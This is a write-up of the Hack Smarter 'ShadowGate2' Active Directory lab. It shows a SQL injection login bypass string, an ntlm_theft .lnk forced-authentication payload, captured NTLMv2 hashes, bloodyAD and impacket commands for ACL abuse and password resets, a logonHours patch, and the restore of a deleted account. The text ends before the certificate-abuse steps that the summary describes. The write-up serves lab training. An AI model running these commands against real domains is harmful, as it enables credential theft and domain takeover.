# ShadowGate2 - Hack Smarter - Medium
December 22, 2026 · @Gh0ulH4x

| Property | Value |
| --- | --- |
| **Platform** | Hack Smarter (hacksmarter.org) |
| **Name** | ShadowGate2 |
| **Target** | 10.1.23.115 |
| **Domain** | shadowgate.local |
| **DC** | SG-DC01 |
| **OS** | Windows Server 2019 (Build 17763) |
| **Difficulty** | Medium |

---

## Summary

ShadowGate2 is a single-host Active Directory lab dressed up as a corporate internal penetration test against "ShadowGate," a fictional cybersecurity vendor undergoing SOC 2 certification. The box exposes a standard DC port set (DNS, Kerberos, LDAP, SMB, RPC, MSSQL, WinRM) plus an IIS front end. The public site leaks a hidden dev vhost (`dev.shadowgate.local`) in its client-side JS, and that dev portal names `mitch.r` as the human who reviews every uploaded file and describes an upload-to-`dev$`-share workflow. The portal's login is vulnerable to a classic SQL injection auth bypass (`admin' AND 1=1 -- -`), and the upload feature accepts any file extension. We weaponize that combination with `ntlm_theft` to generate a `.lnk` that forces an NTLM auth back to us the moment `mitch.r` (or an automated reviewer) browses the uploaded folder, catch the NTLMv2-SSP hash with `responder`, and crack it offline to get our first foothold.

From there the box is a long BloodHound-driven credential chain: `mitch.r` can force-reset `ryan.j` and `milo.w` (ryan.j is a dead end), `milo.w` has `WriteOwner` on `svc_mssql`, which we flip to `GenericAll` and take over. `svc_mssql` is a Windows-auth MSSQL login with an `IMPERSONATE` grant on `bogdan.r`, so we use SQL Server's linked-login impersonation to trigger a second outbound NTLM auth, catch `bogdan.r`'s hash with `responder` again, and crack it. `bogdan.r` has `GenericAll` over `oscar.m`, whose logon is blocked by an empty `logonHours` attribute until we patch it to all-FF via `bloodyAD`, netting us WinRM and `user.txt`.

The real twist is in `oscar.m`'s own mailbox: a termination notice from `mitch.r` says a departed employee, `sam.h`, owned certificate-issuance management (`Manage-CA`) and that a recently-found ADCS ESC-style misconfiguration was mitigated only by firewalling off the enrollment ports — with an explicit warning not to try tunneling around that block. `oscar.m`'s writable-attribute list shows a tombstoned `sam.h` object sitting in `CN=Deleted Objects`; we restore it, reset its password, and find it holds CA-officer rights (**ESC7**) plus enrollment rights on a `Shadowgate-EnrollmentAgent` template with the Certificate Request Agent EKU (**ESC3**). Chaining ESC7 (self-add as CA officer) into ESC3 (enrollment-agent cert → on-behalf-of request for the `User` template as `Administrator`) yields a usable Administrator certificate without ever touching the blocked enrollment ports directly — RPC-based `certipy` requests route around the firewall rule entirely. We authenticate with that cert over an LDAP shell, add `sam.h` to Domain Admins, DCSync the full NTDS, and pass-the-hash as `Administrator` for `root.txt`.

---

## Reconnaissance

### 1. Port Scan

```bash
PORT      STATE SERVICE       REASON          VERSION
53/tcp    open  domain        syn-ack ttl 126 Simple DNS Plus
80/tcp    open  http          syn-ack ttl 126 Microsoft IIS httpd 10.0
88/tcp    open  kerberos-sec  syn-ack ttl 126 Microsoft Windows Kerberos (server time: 2026-08-09 20:57:50Z)
135/tcp   open  msrpc         syn-ack ttl 126 Microsoft Windows RPC
139/tcp   open  netbios-ssn   syn-ack ttl 126 Microsoft Windows netbios-ssn
389/tcp   open  ldap          syn-ack ttl 126 Microsoft Windows Active 8469 04e7 6f9e
445/tcp   open  microsoft-ds? syn-ack ttl 126
464/tcp   open  kpasswd5?     syn-ack ttl 126
593/tcp   open  ncacn_http    syn-ack ttl 126 Microsoft Windows RPC over HTTP 1.0
1433/tcp  open  ms-sql-s      syn-ack ttl 126 Microsoft SQL Server 2019 
3268/tcp  open  ldap          syn-ack ttl 126 Microsoft Windows Active 8469 04e7 6f9e
3269/tcp  open  ssl/ldap      syn-ack ttl 126 Microsoft Windows Active 
3389/tcp  open  ms-wbt-server syn-ack ttl 126 Microsoft Terminal Services
| ssl-cert: Subject: commonName=SG-DC01.shadowgate.local
| Issuer: commonName=SG-DC01.shadowgate.local
5985/tcp  open  http          syn-ack ttl 126 Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-title: Not Found
|_http-server-header: Microsoft-HTTPAPI/2.0
9389/tcp  open  mc-nmf        syn-ack ttl 126 .NET Message Framing
49664/tcp open  msrpc         syn-ack ttl 126 Microsoft Windows RPC
49665/tcp open  msrpc         syn-ack ttl 126 Microsoft Windows RPC
49666/tcp open  msrpc         syn-ack ttl 126 Microsoft Windows RPC
49668/tcp open  msrpc         syn-ack ttl 126 Microsoft Windows RPC
49669/tcp open  ncacn_http    syn-ack ttl 126 Microsoft Windows RPC over HTTP 1.0
49670/tcp open  msrpc         syn-ack ttl 126 Microsoft Windows RPC
49675/tcp open  msrpc         syn-ack ttl 126 Microsoft Windows RPC
49678/tcp open  msrpc         syn-ack ttl 126 Microsoft Windows RPC
49694/tcp open  msrpc         syn-ack ttl 126 Microsoft Windows RPC
49699/tcp open  msrpc         syn-ack ttl 126 Microsoft Windows RPC
49740/tcp open  msrpc         syn-ack ttl 126 Microsoft Windows RPC
49831/tcp open  msrpc         syn-ack ttl 126 Microsoft Windows RPC
54311/tcp open  ms-sql-s      syn-ack ttl 126 Microsoft SQL Server 2019 15.00.2000.00; RTM
```

Single Windows host doing everything: DC, web, MSSQL. Domain confirmed via the RPC/LDAP anonymous bind:

```bash
|     Target_Name: SHADOWGATE
|     NetBIOS_Domain_Name: SHADOWGATE
|     NetBIOS_Computer_Name: SG-DC01
|     DNS_Domain_Name: shadowgate.local
|     DNS_Computer_Name: SG-DC01.shadowgate.local
|     DNS_Tree_Name: shadowgate.local
|_    Product_Version: 10.0.17763
```

### 2. SMB Null Session

```bash
$ netexec smb $TARGET -u "" -p ""
SMB         10.1.23.115     445    SG-DC01          [*] Windows 10 / Server 2019 Build 17763 x64 (name:SG-DC01) (domain:shadowgate.local) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.1.23.115     445    SG-DC01          [+] shadowgate.local\:
```

```bash
└─$ netexec smb $TARGET -u "" -p "" --shares
SMB         10.1.23.115     445    SG-DC01          [*] Windows 10 / Server 2019 Build 17763 x64 (name:SG-DC01) (domain:shadowgate.local) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.1.23.115     445    SG-DC01          [+] shadowgate.local\:
SMB         10.1.23.115     445    SG-DC01          [-] Error enumerating shares: STATUS_ACCESS_DENIED
```

> **Dead end:** null-session share listing is denied outright — no anonymous SMB foothold here, so the path has to run through the web front end instead.

---

## 3. Web Enumeration — Port 80

```bash
$ whatweb http://10.1.23.115
http://10.1.23.115 [200 OK] Country[RESERVED][ZZ], Email[careers@shadowgate.com,security@shadowgate.com], HTML5, HTTPServer[Microsoft-IIS/10.0], IP[10.1.23.115], Microsoft-IIS[10.0], Script, Title[ShadowGate | Advanced Cyber Security Solutions], X-Powered-By[ASP.NET]
```

The page's client-side JS leaks an internal dev vhost:

```html
 <!-- Client-side configuration (used by frontend components) -->
    <script>
    const DEV_BASE_URL = "http://dev.shadowgate.local";
    const ENV = "production";
    </script>
</head>
<body>
```

Added it to `/etc/hosts`:

```bash
echo "10.1.23.115 dev.shadowgate.local shadowgate.local SG-DC01.shadowgate.local shadowgate.local SG-DC01" | sudo tee -a /etc/hosts
```

The dev portal advertises a file-upload workflow and names a specific reviewer:

```html
Developer Portal Features
Secure File Upload System
Development Environment Access
— Coming Soon —
Real-time Threat Monitoring
— Coming Soon —
Network Security Dashboard
— Coming Soon —
Secure Development Tools
— Coming Soon —
Malware Analysis Suite
— Coming Soon —
Identity & Access Management
— Coming Soon —
Encrypted Document Storage
— Coming Soon —
Vulnerability Scanner
— Coming Soon —
Security Analytics
— Coming Soon —
File Upload Workflow
 Developer Upload: Upload your files to the secure development portal
 Automated Processing: Files are automatically transferred to the dev$ network share
 Security Review: All uploaded files are reviewed and processed by mitch.r
 Secure Storage: Files are stored in encrypted format with access logging
```

```hint 
 Security Review: All uploaded files are reviewed and processed by mitch.r
```

That line is the whole hint — **`mitch.r`** is our target username, and whatever we upload gets opened by a human (or a scripted reviewer acting as one) on the `dev$` share.

Confirmed the account actually exists with kerbrute:

```bash
Version: v1.0.3 (9dad6e1) - 08/09/26 - Ronnie Flathers @ropnop

2026/08/09 18:21:23 >  Using KDC(s):
2026/08/09 18:21:23 >  	10.1.23.115:88

2026/08/09 18:21:23 >  [+] VALID USERNAME:	 mitch.r@shadowgate.local
2026/08/09 18:21:23 >  Done! Tested 1 usernames (1 valid) in 0.277 seconds
```

---

## 4. Foothold -> SQLi Login Bypass -> Forced-Auth Upload -> `mitch.r`

The dev portal's login form is injectable — classic auth bypass:

```notes
- Login bypass using SQL injection: admin' AND 1=1 -- -
- Upload vulnerability discovered
- all types extension files were accepted
```

With auth bypassed and the upload filter accepting any extension, we generate a full `ntlm_theft` payload set and upload the `.lnk` variant, which fires an outbound SMB auth the instant the folder is browsed — no user interaction with the file itself required, just folder enumeration by the reviewer.

```bash
$ git clone https://github.com/Greenwolf/ntlm_theft.git
Cloning into 'ntlm_theft'...
remote: Enumerating objects: 151, done.
remote: Counting objects: 100% (38/38), done.
remote: Compressing objects: 100% (14/14), done.
remote: Total 151 (delta 31), reused 24 (delta 24), pack-reused 113 (from 1)
Receiving objects: 100% (151/151), 2.12 MiB | 4.88 MiB/s, done.
Resolving deltas: 100% (73/73), done.
$ cd ntlm_theft
$ python3 ntlm_theft.py -g all -s 10.1.23.115 -f Project
/home/kali/Tools/AD_Tools/ntlm_theft/ntlm_theft.py:168: SyntaxWarning: invalid escape sequence '\l'
  location.href = 'ms-word:ofe|u|\\''' + server + '''\leak\leak.docx';
Created: Project/Project.scf (BROWSE TO FOLDER)
Created: Project/Project-(url).url (BROWSE TO FOLDER)
Created: Project/Project-(icon).url (BROWSE TO FOLDER)
Created: Project/Project.lnk (BROWSE TO FOLDER)
Created: Project/Project.rtf (OPEN)
Created: Project/Project-(stylesheet).xml (OPEN)
Created: Project/Project-(fulldocx).xml (OPEN)
Created: Project/Project.htm (OPEN FROM DESKTOP WITH CHROME, IE OR EDGE)
Created: Project/Project-(handler).htm (OPEN FROM DESKTOP WITH CHROME, IE OR EDGE)
Created: Project/Project-(includepicture).docx (OPEN)
Created: Project/Project-(remotetemplate).docx (OPEN)
Created: Project/Project-(frameset).docx (OPEN)
Created: Project/Project-(externalcell).xlsx (OPEN)
Created: Project/Project.wax (OPEN)
Created: Project/Project.m3u (OPEN IN WINDOWS MEDIA PLAYER ONLY)
Created: Project/Project.asx (OPEN)
Created: Project/Project.jnlp (OPEN)
Created: Project/Project.application (DOWNLOAD AND OPEN)
Created: Project/Project.pdf (OPEN AND ALLOW)
Created: Project/zoom-attack-instructions.txt (PASTE TO CHAT)
Created: Project/Project.library-ms (BROWSE TO FOLDER)
Created: Project/Autorun.inf (BROWSE TO FOLDER)
Created: Project/desktop.ini (BROWSE TO FOLDER)
Created: Project/Project.theme (THEME TO INSTALL
Generation Complete.
```

Uploaded **`Project.lnk`** and started `responder` to catch the callback:

```bash
sudo responder -I tun0

[+] Listening for events...

[SMB] NTLMv2-SSP Client   : 10.1.23.115
[SMB] NTLMv2-SSP Username : SHADOWGATE\mitch.r
[SMB] NTLMv2-SSP Hash     : mitch.r::SHADOWGATE:e0318f70916610a7:A1FCB5C66AEA047DE2FDA3267C53F747:0101000000000000003B75FC3228DD01DDBA784FE164353600000000020008004F0050004D00340001001E00570049004E002D003100470054004100420042003800420054004D00410004003400570049004E002D003100470054004100420042003800420054004D0041002E004F0050004D0034002E004C004F00430041004C00030014004F0050004D0034002E004C004F00430041004C00050014004F0050004D0034002E004C004F00430041004C0007000800003B75FC3228DD0106000400020000000800300030000000000000000100000000200000D976B2CF5F14A6D860F8F8009B918597F5D6CF879F2B6B3FE3A1124252BDD78D0A001000000000000000000000000000000000000900220063006900660073002F00310030002E003200300030002E00370038002E00320030000000000000000000
```

Cracked the NTLMv2-SSP hash with hashcat: **`mitch.r : [REDACTED]`**.

---

## 5. BloodHound Collection & First Pivot — `mitch.r` → `milo.w`

```bash
bloodhound-python \
  -u 'mitch.r' \
  -p '[REDACTED]' \
  -d 'shadowgate.local' \
  -ns $TARGET \
  -dc 'SG-DC01' \
  -c All
```

```bash
MITCH.R@SHADOWGATE.LOCAL
 -ForceChangePassword - RYAN.J@SHADOWGATE.LOCAL
 -ForceChangePassword - MILO.W@SHADOWGATE.LOCAL
```

Confirmed write access with BloodyAD:

```bash
$ bloodyad \
--host "$TARGET" \
-d "$DOMAIN" \
-u "$USER" \
-p "$PASS" \
get writable

distinguishedName: CN=S-1-5-11,CN=ForeignSecurityPrincipals,DC=shadowgate,DC=local
permission: WRITE

distinguishedName: CN=mitch.r,CN=Users,DC=shadowgate,DC=local
permission: WRITE

distinguishedName: DC=shadowgate.local,CN=MicrosoftDNS,DC=DomainDnsZones,DC=shadowgate,DC=local
permission: CREATE_CHILD

distinguishedName: DC=_msdcs.shadowgate.local,CN=MicrosoftDNS,DC=ForestDnsZones,DC=shadowgate,DC=local
permission: CREATE_CHILD
```

Force-reset both candidates:

```bash
bloodyad \
  --host "$TARGET" \
  -d "$DOMAIN" \
  -u "$USER" \
  -p "$PASS" \
  set password $VICTIM '[REDACTED]'
[+] Password changed successfully!
```

**`ryan.j : [REDACTED]`** — confirmed working:

```bash
$ nxc smb 10.1.23.115 -u "ryan.j" -p "$PASS"
SMB         10.1.23.115      445    SG-DC01          [*] Windows 10 / Server 2019 Build 17763 x64 (name:SG-DC01) (domain:shadowgate.local) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.1.23.115      445    SG-DC01          [+] shadowgate.local\ryan.j:[REDACTED]
```

> **Dead end — `ryan.j`:** no outbound ACL edges and nothing further in scope for this account in BloodHound. Pivoted to `milo.w` instead.

**`milo.w : [REDACTED]`**:

```bash
$ nxc smb 10.1.23.115 -u "milo.w" -p "$PASS"
SMB         10.1.23.115      445    SG-DC01          [*] Windows 10 / Server 2019 Build 17763 x64 (name:SG-DC01) (domain:shadowgate.local) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.1.23.115      445    SG-DC01          [+] shadowgate.local\milo.w:[REDACTED]
```

---

## 6. `milo.w` → `WriteOwner` → `svc_mssql`

BloodHound mapped a `WriteOwner` edge:

```bash
milo.w -> WriteOwner -> SVC_MSSQL@SHADOWGATE.LOCAL
```

Took ownership of `svc_mssql` away from Domain Admins:

```bash
$ impacket-owneredit \
  -action write \
  -new-owner "$USER" \
  -target "$VICTIM" \
  -dc-ip "$TARGET" \
  "$DOMAIN/$USER:$PASS" \
  -debug
Impacket v0.14.0.dev0 - Copyright Fortra, LLC and its affiliated companies

[+] Impacket Library Installation Path: /usr/lib/python3/dist-packages/impacket
[+] Initializing domainDumper()
[+] Target principal found in LDAP (svc_mssql)
[+] Found new owner SID: S-1-5-21-2396436576-3267128377-3646372360-1108
[*] Current owner information below
[*] - SID: S-1-5-21-2396436576-3267128377-3646372360-512
[*] - sAMAccountName: Domain Admins
[*] - distinguishedName: CN=Domain Admins,CN=Users,DC=shadowgate,DC=local
[+] Attempt to modify the OwnerSid
[*] OwnerSid modified successfully!
```

Owner is now `milo.w`, so we grant ourselves `GenericAll`:

```bash
$ bloodyad \
  --host "$TARGET" \
  -d "$DOMAIN" \
  -u "$USER" \
  -p "$PASS" \
  add genericAll "$VICTIM" "$USER"
[+] milo.w has now GenericAll on svc_mssql
```

And reset the password:

```bash
 bloodyad \
  --host "$TARGET" \
  -d "$DOMAIN" \
  -u "$USER" \
  -p "$PASS" \
  set password "$VICTIM" "$PASS"
[+] Password changed successfully!
```

**`svc_mssql : [REDACTED]`**:

```bash
$ nxc smb 10.1.23.115 -u "svc_mssql" -p "$PASS"
SMB         10.1.23.115      445    SG-DC01          [*] Windows 10 / Server 2019 Build 17763 x64 (name:SG-DC01) (domain:shadowgate.local) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.1.23.115      445    SG-DC01          [+] shadowgate.local\svc_mssql:[REDACTED]
```

---

## 7. MSSQL — `IMPERSONATE` → Forced Auth Round Two → `bogdan.r`

```bash
$ impacket-mssqlclient  'svc_mssql:[REDACTED]'@shadowgate.local -windows-auth

SHADOWGATE\svc_mssql
SQL (SHADOWGATE\svc_mssql  guest@msdb)> SELECT DB_NAME();
----
msdb
SQL (SHADOWGATE\svc_mssql  guest@msdb)> SELECT IS_SRVROLEMEMBER('sysadmin');
-
0
SQL (SHADOWGATE\svc_mssql  guest@msdb)> use master
ENVCHANGE(DATABASE): Old Value: msdb, New Value: master
INFO(SG-DC01\SQLEXPRESS): Line 1: Changed database context to 'master'.
SQL (SHADOWGATE\svc_mssql  guest@master)> SELECT SUSER_SNAME();
--------------------
SHADOWGATE\svc_mssql
SQL (SHADOWGATE\svc_mssql  guest@master)> SELECT DB_NAME();
------
master
SQL (SHADOWGATE\svc_mssql  guest@master)> SELECT IS_SRVROLEMEMBER('sysadmin');
-
0
SQL (SHADOWGATE\svc_mssql  guest@master)> enum_logins
name                   type_desc       is_disabled   sysadmin   securityadmin   serveradmin   setupadmin   processadmin   diskadmin   dbcreator   bulkadmin
--------------------   -------------   -----------   --------   -------------   -----------   ----------   ------------   ---------   ---------   ---------
sa                     SQL_LOGIN                 1          1               0             0            0              0           0           0           0
SHADOWGATE\svc_mssql   WINDOWS_LOGIN             0          0               0             0            0              0           0           0           0
SHADOWGATE\bogdan.r    WINDOWS_LOGIN             0          0               0             0            0              0           0           0           0

SQL (SHADOWGATE\svc_mssql  guest@master)> enum_impersonate
execute as   database   permission_name   state_desc   grantee                grantor
----------   --------   ---------------   ----------   --------------------   -------------------
b'LOGIN'     b''        IMPERSONATE       GRANT        SHADOWGATE\svc_mssql   SHADOWGATE\bogdan.r
SQL (SHADOWGATE\svc_mssql  guest@master)> enum_links
SRV_NAME             SRV_PROVIDERNAME   SRV_PRODUCT   SRV_DATASOURCE       SRV_PROVIDERSTRING   SRV_LOCATION   SRV_CAT
------------------   ----------------   -----------   ------------------   ------------------   ------------   -------
SG-DC01\SQLEXPRESS   SQLNCLI            SQL Server    SG-DC01\SQLEXPRESS   NULL                 NULL           NULL
Linked Server   Local Login   Is Self Mapping   Remote Login
-------------   -----------   ---------------   ------------
SQL (SHADOWGATE\svc_mssql  guest@master)> enum_owner
Database     Owner
----------   ------------------------
master       sa
tempdb       sa
model        sa
msdb         sa
ShadowGate   SHADOWGATE\Administrator
SQL (SHADOWGATE\svc_mssql  guest@master)>
```

**Key finding:**

```bash
execute     permission_name      grantee                grantor

b'LOGIN'   IMPERSONATE      SHADOWGATE\svc_mssql   SHADOWGATE\bogdan.r
```

`svc_mssql` is a Windows-auth login and can `IMPERSONATE` `bogdan.r` server-side — the box's design uses this as a second NTLM forced-auth trigger (the impersonated context performs an outbound auth we can catch). Relit `responder`:

```bash
sudo responder -I tun0
bogdan.r::SHADOWGATE:3ec4838d8101051d:49D070B8A4106F0FBB854C8D768C56D2:010100000000000080CABEDE6028DD016AEA85D1930AF7010000000002000800520048005800320001001E00570049004E002D004A0031005A0046005100420032005A005A004A00470004003400570049004E002D004A0031005A0046005100420032005A005A004A0047002E0052004800580032002E004C004F00430041004C000300140052004800580032002E004C004F00430041004C000500140052004800580032002E004C004F00430041004C0007000800080CABEDE6028DD0106000400020000000800300030000000000000000000000000300000217AD7A61D3F006299FDA28824CDD2C28A1EC265C8092138E866FDEF2F874E8F0A001000000000000000000000000000000000000900220063006900660073002F00310030002E003200300030002E00370038002E00320030000000000000000000
```

Cracked with hashcat:

```Creds
USER=bogdan.r
PASS=[REDACTED]
```

---

## 8. `bogdan.r` → `GenericAll` → `oscar.m` → `STATUS_INVALID_LOGON_HOURS`

```bash
BOGDAN.R -> 
-GenericALL -< DANIEL.R
-GenericALL -< OSCAR.M
```

Reset `oscar.m`'s password:

```bash
$bloodyad \
  --host "$TARGET" \
  -d "$DOMAIN" \
  -u "$USER" \
  -p "[REDACTED]" \
  set password "oscar.m" '[REDACTED]'
[+] Password changed successfully!
```

WinRM login fails outright and SMB succeeds but is locked out of logon hours:

```bash
$ nxc winrm "$TARGET" \
  -u 'oscar.m' \
  -p '[REDACTED]' \
  -d "$DOMAIN"
WINRM       10.1.23.115      5985   SG-DC01          [*] Windows 10 / Server 2019 Build 17763 (name:SG-DC01) (domain:shadowgate.local)
/usr/lib/python3/dist-packages/spnego/_ntlm_raw/crypto.py:46: CryptographyDeprecationWarning: ARC4 has been moved to cryptography.hazmat.decrepit.ciphers.algorithms.ARC4 and will be removed from cryptography.hazmat.primitives.ciphers.algorithms in 48.0.0.
  arc4 = algorithms.ARC4(self._key)
WINRM       10.1.23.115      5985   SG-DC01          [-] \oscar.m:[REDACTED]

┌──(kali㉿kali)-[~]
└─$ nxc smb "$TARGET" \
  -u 'oscar.m' \
  -p '[REDACTED]' \
  -d "$DOMAIN"
SMB         10.1.23.115      445    SG-DC01          [*] Windows 10 / Server 2019 Build 17763 x64 (name:SG-DC01) (domain:shadowgate.local) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.1.23.115      445    SG-DC01          [-] \oscar.m:[REDACTED] STATUS_INVALID_LOGON_HOURS
```

> **Trap:** `oscar.m`'s account has an `AD logon hours` restriction set to all zeros — there is no hour of the week it's allowed to authenticate. The password is correct; the account is just time-gated shut.

Checked the raw attribute over LDAP:

```bash
sAMAccountName userAccountControl memberOf logonHours userWorkstations accountExpires
# extended LDIF
#
# LDAPv3
# base <DC=shadowgate,DC=local> with scope subtree
# filter: (&(objectClass=user)(sAMAccountName=oscar.m))
# requesting: sAMAccountName userAccountControl memberOf logonHours userWorkstations accountExpires
#

# oscar.m, Users, shadowgate.local
dn: CN=oscar.m,CN=Users,DC=shadowgate,DC=local
memberOf: CN=Shadowgate-IT-Support,CN=Users,DC=shadowgate,DC=local
memberOf: CN=Remote Management Users,CN=Builtin,DC=shadowgate,DC=local
userAccountControl: 66048
logonHours:: AAAAAAAAAAAAAAAAAAAAAAAAAAAA
accountExpires: 9223372036854775807
sAMAccountName: oscar.m
```

**Issue:** `logonHours:: AAAAAAAAAAAAAAAAAAAAAAAAAAAA` — base64 of 21 zero bytes, meaning zero allowed hours across the whole week.

Since `bogdan.r` has `GenericAll` on `oscar.m`, we can write that attribute directly (`logonHours` is a 21-byte bitmask, 1 bit per hour — all-`0xFF` means always allowed):

```bash
$ bloodyad \
  --host "$TARGET" \
  -d "$DOMAIN" \
  -u 'bogdan.r' \
  -p '[REDACTED]' \
  set object \
  'CN=oscar.m,CN=Users,DC=shadowgate,DC=local' \
  logonHours \
  --raw \
  --b64 \
  -v '////////////////////////////'
[+] CN=oscar.m,CN=Users,DC=shadowgate,DC=local's logonHours has been updated
```

Verified:

```bash
─$ nxc smb "$TARGET" \
  -u 'oscar.m' \
  -p '[REDACTED]' \
  -d "$DOMAIN"
SMB         10.1.23.115      445    SG-DC01          [*] Windows 10 / Server 2019 Build 17763 x64 (name:SG-DC01) (domain:shadowgate.local) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.1.23.115      445    SG-DC01          [+] \oscar.m:[REDACTED]

$ nxc winrm "$TARGET" \
  -u 'oscar.m' \
  -p '[REDACTED]' \
  -d "$DOMAIN"
WINRM       10.1.23.115      5985   SG-DC01          [*] Windows 10 / Server 2019 Build 17763 (name:SG-DC01) (domain:shadowgate.local)
/usr/lib/python3/dist-packages/spnego/_ntlm_raw/crypto.py:46: CryptographyDeprecationWarning: ARC4 has been moved to cryptography.hazmat.decrepit.ciphers.algorithms.ARC4 and will be removed from cryptography.hazmat.primitives.ciphers.algorithms in 48.0.0.
  arc4 = algorithms.ARC4(self._key)
WINRM       10.1.23.115      5985   SG-DC01          [+] \oscar.m:[REDACTED] (Pwn3d!)
```

---

## 9. Shell as `oscar.m` and `user.txt`

```bash
$ evil-winrm -i "$TARGET" -u "$USER" -p "$PASS"

Evil-WinRM shell v3.9
Warning: Remote path completions is disabled due to ruby limitation: undefined method `quoting_detection_proc'' for module Reline

Data: For more information, check Evil-WinRM GitHub: https://github.com/Hackplayers/evil-winrm#Remote-path-completion

Info: Establishing connection to remote endpoint
*Evil-WinRM* PS C:\Users\oscar.m\Documents> whoami /all

USER INFORMATION
----------------
User Name          SID
================== ==============================================
shadowgate\oscar.m S-1-5-21-2396436576-3267128377-3646372360-1109

GROUP INFORMATION
-----------------
Group Name                                  Type             SID                                            Attributes
=========================================== ================ ============================================== ==================================================
Everyone                                    Well-known group S-1-1-0                                        Mandatory group, Enabled by default, Enabled group
BUILTIN\Remote Management Users             Alias            S-1-5-32-580                                   Mandatory group, Enabled by default, Enabled group
BUILTIN\Users                               Alias            S-1-5-32-545                                   Mandatory group, Enabled by default, Enabled group
BUILTIN\Pre-Windows 2000 Compatible Access  Alias            S-1-5-32-554                                   Mandatory group, Enabled by default, Enabled group
BUILTIN\Certificate Service DCOM Access     Alias            S-1-5-32-574                                   Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\NETWORK                        Well-known group S-1-5-2                                        Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\Authenticated Users            Well-known group S-1-5-11                                       Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\This Organization              Well-known group S-1-5-15                                       Mandatory group, Enabled by default, Enabled group
SHADOWGATE\Shadowgate-IT-Support            Group            S-1-5-21-2396436576-3267128377-3646372360-1115 Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\NTLM Authentication            Well-known group S-1-5-64-10                                    Mandatory group, Enabled by default, Enabled group
Mandatory Label\Medium Plus Mandatory Level Label            S-1-16-8448

PRIVILEGES INFORMATION
----------------------
Privilege Name                Description                    State
============================= ============================== =======
SeMachineAccountPrivilege     Add workstations to domain     Enabled
SeChangeNotifyPrivilege       Bypass traverse checking       Enabled
SeIncreaseWorkingSetPrivilege Increase a process working set Enabled

USER CLAIMS INFORMATION
-----------------------
User claims unknown.
Kerberos support for Dynamic Access Control on this device has been disabled.
```

```bash
*Evil-WinRM* PS C:\Users\oscar.m\Documents> cd ..
dir*Evil-WinRM* PS C:\Users\oscar.m> dir
    Directory: C:\Users\oscar.m
Mode                LastWriteTime         Length Name
----                -------------         ------ ----
d-r---        12/4/2025   1:02 PM                Desktop
d-r---        5/31/2026   7:31 AM                Documents
d-----        12/5/2025   7:06 AM                Mails

*Evil-WinRM* PS C:\Users\oscar.m> cd Desktop
*Evil-WinRM* PS C:\Users\oscar.m\Desktop> dir


    Directory: C:\Users\oscar.m\Desktop


Mode                LastWriteTime         Length Name
----                -------------         ------ ----
-a----        12/4/2025   1:03 PM           6553 user.txt


*Evil-WinRM* PS C:\Users\oscar.m\Desktop> type user.txt

FLAG[shadowgate_user_integrity_breach_7f2c]
```

| Flag | Value |
| --- | --- |
| **user.txt** | `FLAG[shadowgate_user_integrity_breach_7f2c]` |

> **Note on dynamic flags:** the flag content is instance-specific and will differ on a fresh spawn of the box.

---

## 10. Second Look — `oscar.m`'s Own Writable Attributes & a Tombstoned Object

A follow-up `bloodyAD get writable --detail` run as `oscar.m` turns up nothing exploitable on its *own* object (a wall of self-writable attributes every account has), but one entry stands out: a deleted/tombstoned object still sitting in `CN=Deleted Objects` with its distinguished name intact.

```bash
$ bloodyad --host '10.1.23.115' -d 'shadowgate.local' -u 'oscar.m' -p '[REDACTED]' get writable --detail

distinguishedName: CN=sam.h\0ADEL:c9316c03-4a09-4d46-9db0-f45925e154f1,CN=Deleted Objects,DC=shadowgate,DC=local
ms-net-ieee-80211-GroupPolicy: CREATE_CHILD
nTFRSSubscriptions: CREATE_CHILD
classStore: CREATE_CHILD
ms-net-ieee-8023-GroupPolicy: CREATE_CHILD
...
isRecycled: WRITE
...
OWNER: WRITE
DACL: WRITE
```

> **Note:** this account's `Mails` folder was sitting right there from the earlier `dir` listing — worth reading before chasing the tombstone further.

```bash
Evil-WinRM* PS C:\Users\oscar.m\Documents> cat "C:/Users/oscar.m/Mails/termination_notice_sam_h.eml"
From: mitch.r
To: oscar.m
Subject: Update Regarding Sam H.'s Departure

Hi Oscar,

I wanted to inform you that Sam H. has officially resigned from his position. His user account is no longer needed and should be removed from the system.

Additionally, since Sam was responsible for certificate issuance management (Manage-CA), please identify a suitable replacement to ensure that our certificate services continue operating without interruption.

During a recent internal review, we also identified a potential ESC-related misconfiguration within our Active Directory Certificate Services environment. While no abuse has been confirmed, the configuration could allow unintended certificate enrollment or privilege escalation if left unmanaged. This finding further emphasizes the need for proper ownership and oversight of the CA role.

As a temporary security measure, the LDAP/RPC enrollment ports on the CA server have been blocked at the firewall, since there is currently no designated staff member to oversee certificate operations.

Please note:
If no suitable successor for Sam's role is appointed in a timely manner, we may be required to shut down the certificate service entirely. Without proper oversight, there is a heightened risk that someone could attempt to bypass or tunnel around the firewall restrictions, especially in light of the identified ESC weakness, leading to potential misuse of our enrollment endpoints. This measure would be taken to ensure the security and integrity of our environment.

Once a new responsible person is appointed, the blocked ports can be re-enabled to restore full certificate enrollment capabilities.

Let me know once the account has been removed and when you have identified a candidate for the role.

Regards,
Mitch R.
```

> **Why this matters:** the email tells us exactly what to go chase — `sam.h` still holds `Manage-CA` rights, an ESC weakness exists, and someone deliberately firewalled off LDAP/RPC enrollment ports to mitigate it. `sam.h`'s AD object was deleted, not disabled, but Microsoft's tombstone/recycle-bin lifecycle means it's still restorable within the retention window — and `oscar.m` has `isRecycled: WRITE` on it.

Restored it:

```bash
└─$ bloodyad --host '10.1.23.115' -d 'shadowgate.local' -u 'oscar.m' -p '[REDACTED]' set restore 'sam.h'
[+] sam.h has been restored successfully under CN=sam.h,CN=Users,DC=shadowgate,DC=local
```

Reset its password (the restored object keeps whatever ACLs it had before deletion, and `oscar.m`'s rights on the tombstone carried the write access needed here):

```bash
└─$ bloodyad --host '10.1.23.115' -d 'shadowgate.local' -u 'oscar.m' -p '[REDACTED]' set password 'sam.h' '[REDACTED]'
[+] Password changed successfully!
```

**`sam.h : [REDACTED]`** — confirmed, with shares now visible including the `dev$` share referenced on the website:

```bash
